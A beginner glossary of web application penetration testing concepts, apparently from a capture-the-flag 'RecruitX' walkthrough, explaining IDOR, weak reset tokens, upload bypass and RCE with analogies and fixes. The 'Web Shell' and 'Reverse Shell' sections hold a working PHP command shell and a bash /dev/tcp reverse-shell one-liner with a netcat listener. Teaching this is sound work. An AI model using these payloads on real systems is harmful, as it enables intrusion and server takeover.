# Beginner Concepts — Web Application Penetration Testing

> Essential concepts every beginner needs to understand before diving into web app pentesting.  
> Click any section to expand it. Each concept includes a plain-English explanation and a real-world analogy.

---

## Table of Contents

- [Fundamentals](#fundamentals)
- [Networking](#networking)
- [Technologies (LAMP Stack)](#technologies-lamp-stack)
- [Tools](#tools)
- [Vulnerabilities](#vulnerabilities)
- [Attack Techniques](#attack-techniques)
- [Defenses](#defenses)
- [Web Concepts](#web-concepts)

---

## Fundamentals

<details>
<summary><strong>Penetration Testing</strong> — Core concept</summary>

**What it is:**  
An authorized simulated attack on a system to find security weaknesses before real attackers do.

**Analogy:**  
Like hiring a locksmith to try breaking into your own house — so you can fix the locks before a burglar tries.

</details>

---

<details>
<summary><strong>Reconnaissance</strong> — Phase 1</summary>

**What it is:**  
The information-gathering phase. You learn everything about the target before attempting any attack.

**Analogy:**  
A thief casing a bank — studying the layout, guards, cameras, and entry points before doing anything.

**In practice:**  
Nmap scanning, reading HTTP headers, Gobuster directory brute-forcing.

</details>

---

<details>
<summary><strong>Vulnerability Chaining</strong> — Core concept</summary>

**What it is:**  
Combining multiple low/medium severity vulnerabilities to achieve a high-severity outcome. No single flaw here caused full compromise alone.

**Example from this room:**  
IDOR leaked the admin email → password reset gave us the token → admin panel had the upload → upload gave us RCE. Remove any one link, the chain breaks.

**Analogy:**  
Each vulnerability is a step on a staircase. No single step reaches the top floor, but together they do.

</details>

---

<details>
<summary><strong>Allowlist vs Blocklist</strong> — Security concept</summary>

**What it is:**  
- **Blocklist** = reject known bad values. Always loses because attackers find values you forgot to block.  
- **Allowlist** = only permit known good values. Far more secure.

**Example:**  
The app blocked `.php` but missed `.phtml`, `.php5`, `.phar`, etc.  
An allowlist of `[.pdf, .docx, .jpg]` would have stopped all of them.

**Analogy:**  
A bouncer with a list of banned people (blocklist) vs one with a list of invited guests (allowlist). The second is far more secure.

</details>

---

<details>
<summary><strong>Server-side vs Client-side</strong> — Core concept</summary>

**What it is:**  
- **Client-side** = code running in your browser (HTML, JS). Can be modified or bypassed by anyone.  
- **Server-side** = code running on the server (PHP, Python). This is where real security must live.

**Example:**  
The file upload form used an HTML `accept` attribute to restrict file types — but this only runs in the browser. Anyone can send a raw HTTP request and bypass it completely.

**Analogy:**  
A "no entry" sign on a door is client-side. An actual lock is server-side.

</details>

---

## Networking

<details>
<summary><strong>Port</strong> — Networking</summary>

**What it is:**  
A numbered channel (0–65535) through which network services communicate. Think of an IP address as an apartment building and ports as individual apartment doors.

**Common ports:**
| Port | Service |
|------|---------|
| 22 | SSH (remote access) |
| 80 | HTTP (web) |
| 443 | HTTPS (secure web) |
| 3306 | MySQL (database) |

</details>

---

<details>
<summary><strong>HTTP / HTTPS</strong> — Networking</summary>

**What it is:**  
The protocol your browser uses to communicate with web servers. HTTPS is the encrypted version.

**Analogy:**  
HTTP is the language browsers and servers speak to each other. Every website visit is a series of HTTP requests and responses.

**Why it matters:**  
HTTP headers reveal server software, session cookies, and caching behavior — all useful recon data.

</details>

---

## Technologies (LAMP Stack)

<details>
<summary><strong>LAMP Stack</strong> — Linux + Apache + MySQL + PHP</summary>

**What it is:**  
The classic combination for building web applications. When you identify this stack, you know exactly what attack surfaces to look for.

| Component | Role | Attack surface |
|-----------|------|---------------|
| Linux | Operating system | File permissions, local users |
| Apache | Web server | Misconfigs, version exploits |
| MySQL | Database | SQL injection |
| PHP | Scripting language | File upload, code execution |

</details>

---

<details>
<summary><strong>Apache</strong> — Web server</summary>

**What it is:**  
One of the most popular web server programs. It receives HTTP requests and serves web pages back to the browser.

**Why it matters:**  
Version leakage (e.g. `Apache/2.4.58`) in response headers gives attackers information about known vulnerabilities in that specific version.

</details>

---

<details>
<summary><strong>PHP</strong> — Scripting language</summary>

**What it is:**  
A scripting language that runs on the web server. It builds web pages dynamically — reading databases, processing forms, generating HTML.

**Analogy:**  
PHP is like the kitchen of a restaurant — the customer (browser) only sees the finished plate (HTML), not the cooking process.

**Why it matters:**  
PHP files can execute system commands. If an attacker uploads a `.php` (or `.phtml`) file, they can run arbitrary commands on the server.

</details>

---

<details>
<summary><strong>MySQL</strong> — Database</summary>

**What it is:**  
A popular database system. Web applications store users, passwords, posts, and all other data in MySQL tables.

**Why it matters:**  
Running on port `3306`. PHP code queries MySQL to fetch or save data. If inputs aren't sanitized, SQL injection attacks become possible.

</details>

---

<details>
<summary><strong>www-data</strong> — Linux user</summary>

**What it is:**  
The default system user that Apache runs as on Ubuntu/Debian. When you get RCE on a web server, you typically start as `www-data`.

**Why it matters:**  
This user has limited privileges — can read web files and write to uploads, but usually can't read `/root` or modify system files without privilege escalation.

</details>

---

<details>
<summary><strong>/etc/passwd</strong> — Linux file</summary>

**What it is:**  
A Linux file listing all system user accounts — username, user ID, home directory, and shell. Readable by all users by default (passwords are stored elsewhere in `/etc/shadow`).

**Why it matters:**  
Reading it via a web shell reveals users like `ubuntu` and `root`, which helps identify privilege escalation targets.

</details>

---

## Tools

<details>
<summary><strong>Nmap</strong> — Network scanner</summary>

**What it is:**  
Discovers which ports are open on a target machine and what services are running on them.

```bash
nmap -sV -sC -p- TARGET_IP
# -sV  → detect service versions
# -sC  → run default scripts
# -p-  → scan all 65535 ports
```

**Analogy:**  
Knocking on every door and window of a building to see which ones open.

</details>

---

<details>
<summary><strong>Gobuster</strong> — Directory brute-forcer</summary>

**What it is:**  
Tries thousands of common names to discover hidden paths on a web server that aren't linked from the visible site.

```bash
gobuster dir -u http://TARGET_IP -w /usr/share/wordlists/dirbuster/directory-list-2.3-small.txt -x php
```

**Found in this room:** `/admin`, `/api`, `/uploads`, `/reset.php`

**Analogy:**  
Trying every key from a massive keyring on a door, one by one, until one fits.

</details>

---

## Vulnerabilities

<details>
<summary><strong>IDOR — Insecure Direct Object Reference</strong> — High severity</summary>

**What it is:**  
When an application uses a predictable ID (like `?id=6`) to fetch data, but never checks if the logged-in user is allowed to see that data.

**Example:**  
Changing `profile.php?id=6` to `profile.php?id=1` showed another user's profile with no error or authorization check.

**Analogy:**  
A hotel that uses room numbers as door codes — nothing stops you from typing room 105 instead of your own room 104.

**Fix:**  
Server must verify the authenticated user has permission to access the requested resource on every single request.

</details>

---

<details>
<summary><strong>Weak Password Reset Token</strong> — Critical severity</summary>

**What it is:**  
A password reset token must be secret, random, and sent only to the account owner. This app displayed it directly in the HTTP response.

**Three flaws combined:**
1. Token shown in HTTP response (never sent to email)
2. Only 6 digits → 1,000,000 possible values → trivially brute-forceable
3. No rate limiting on guesses

**Analogy:**  
A locksmith that reads the combination over a loudspeaker instead of mailing it to the owner's address.

**Fix:**  
Send token via email only. Use cryptographically random tokens (≥32 characters). Enforce rate limiting.

</details>

---

<details>
<summary><strong>File Upload Vulnerability</strong> — Critical severity</summary>

**What it is:**  
When a web app fails to properly restrict uploaded file types, an attacker can upload a script and execute it on the server.

**Example:**  
The app blocked `.php` but not `.phtml` — an alternative extension Apache still executes as PHP.

**Fix:**  
Use an allowlist (not blocklist). Validate MIME type server-side. Store uploaded files outside the web root.

</details>

---

<details>
<summary><strong>Remote Code Execution (RCE)</strong> — Critical severity</summary>

**What it is:**  
The ability to run arbitrary commands on a remote server. The most severe class of web vulnerability — gives full control over the machine.

**How we got here:**  
Uploaded a PHP web shell → executed `whoami` → got a reverse shell → full interactive access as `www-data`.

</details>

---

## Attack Techniques

<details>
<summary><strong>Brute Force</strong></summary>

**What it is:**  
Trying every possible value until the correct one is found.

**Example:**  
A 6-digit token has only 1,000,000 possibilities. Automated tools can test all of them in seconds.

**Analogy:**  
Trying every combination on a padlock — 0000, 0001, 0002... until it opens.

</details>

---

<details>
<summary><strong>Web Shell</strong></summary>

**What it is:**  
A small malicious script uploaded to a server that accepts commands via HTTP and runs them on the operating system.

```php
<?php
if(isset($_GET['cmd'])) {
    echo "<pre>" . shell_exec($_GET['cmd']) . "</pre>";
}
?>
```

**Usage:** `http://TARGET/uploads/shell.phtml?cmd=whoami`

**Analogy:**  
A remote control hidden inside the server — send a command via the web, it executes on the machine.

</details>

---

<details>
<summary><strong>Reverse Shell</strong></summary>

**What it is:**  
Instead of you connecting to the server, you make the server connect back to you — giving you an interactive terminal session.

```bash
# 1. Start listener on your machine
nc -lvnp 4444

# 2. Trigger via web shell (URL-encoded)
curl "http://TARGET/shell.phtml?cmd=bash+-c+'bash+-i+>%26+/dev/tcp/YOUR_IP/4444+0>%261'"
```

**Why it works:**  
Firewalls often block incoming connections to a server, but allow outgoing ones.

**Analogy:**  
Instead of calling someone who won't pick up, you trick them into calling you.

</details>

---

## Defenses

<details>
<summary><strong>Rate Limiting</strong></summary>

**What it is:**  
A server-side control that limits how many requests a user or IP can make in a given time period, blocking automated attacks.

**Example:**  
No rate limiting on the reset form meant an attacker could try all 1,000,000 token values programmatically without being blocked.

</details>

---

## Web Concepts

<details>
<summary><strong>Session Cookie (PHPSESSID)</strong></summary>

**What it is:**  
After you log in, the server gives your browser a cookie containing a session ID. Every subsequent request sends this cookie so the server knows who you are.

**Security note:**  
The `httponly` flag prevents JavaScript from reading the cookie (reduces XSS risk). This app was missing that flag.

**Analogy:**  
Like a wristband at a theme park — prove you paid once, flash it at every ride.

</details>

---

<details>
<summary><strong>API (Application Programming Interface)</strong></summary>

**What it is:**  
A set of endpoints that let software systems exchange data, usually returning JSON instead of HTML.

**Example:**  
`/api/user?id=1` returned:
```json
{"id":1,"name":"Sarah Mitchell","email":"s.mitchell@recruitx.thm","role":"administrator"}
```
More data than the visible profile page showed — and with no authentication required.

**Analogy:**  
A restaurant's ordering system — a structured way to request specific items rather than walking into the kitchen yourself.

</details>

---

<details>
<summary><strong>MIME Type</strong></summary>

**What it is:**  
A label that identifies what kind of data a file contains — regardless of its extension.

**Why it matters:**  
A PHP file renamed to `image.jpg` still has PHP content. Checking only the extension is easily bypassed. Server-side MIME type validation adds a real layer of defense.

</details>

---

## Quick Reference Cheat Sheet

| Concept | One-liner |
|---------|-----------|
| Penetration testing | Authorized attack to find flaws first |
| Reconnaissance | Gather info before attacking |
| IDOR | Changing an ID to access another user's data |
| Brute force | Try every possible value automatically |
| Web shell | Uploaded script that runs OS commands via HTTP |
| Reverse shell | Server connects back to attacker's listener |
| RCE | Run any command on the remote server |
| Allowlist | Only permit known-good values (better than blocklist) |
| Rate limiting | Block too many requests from one source |
| Client-side | Runs in browser — never trust it for security |
| Server-side | Runs on server — where real validation must happen |
| LAMP | Linux + Apache + MySQL + PHP stack |

---

*Part of the RecruitX Web App Pentest walkthrough. See the main notes for the full attack chain.*
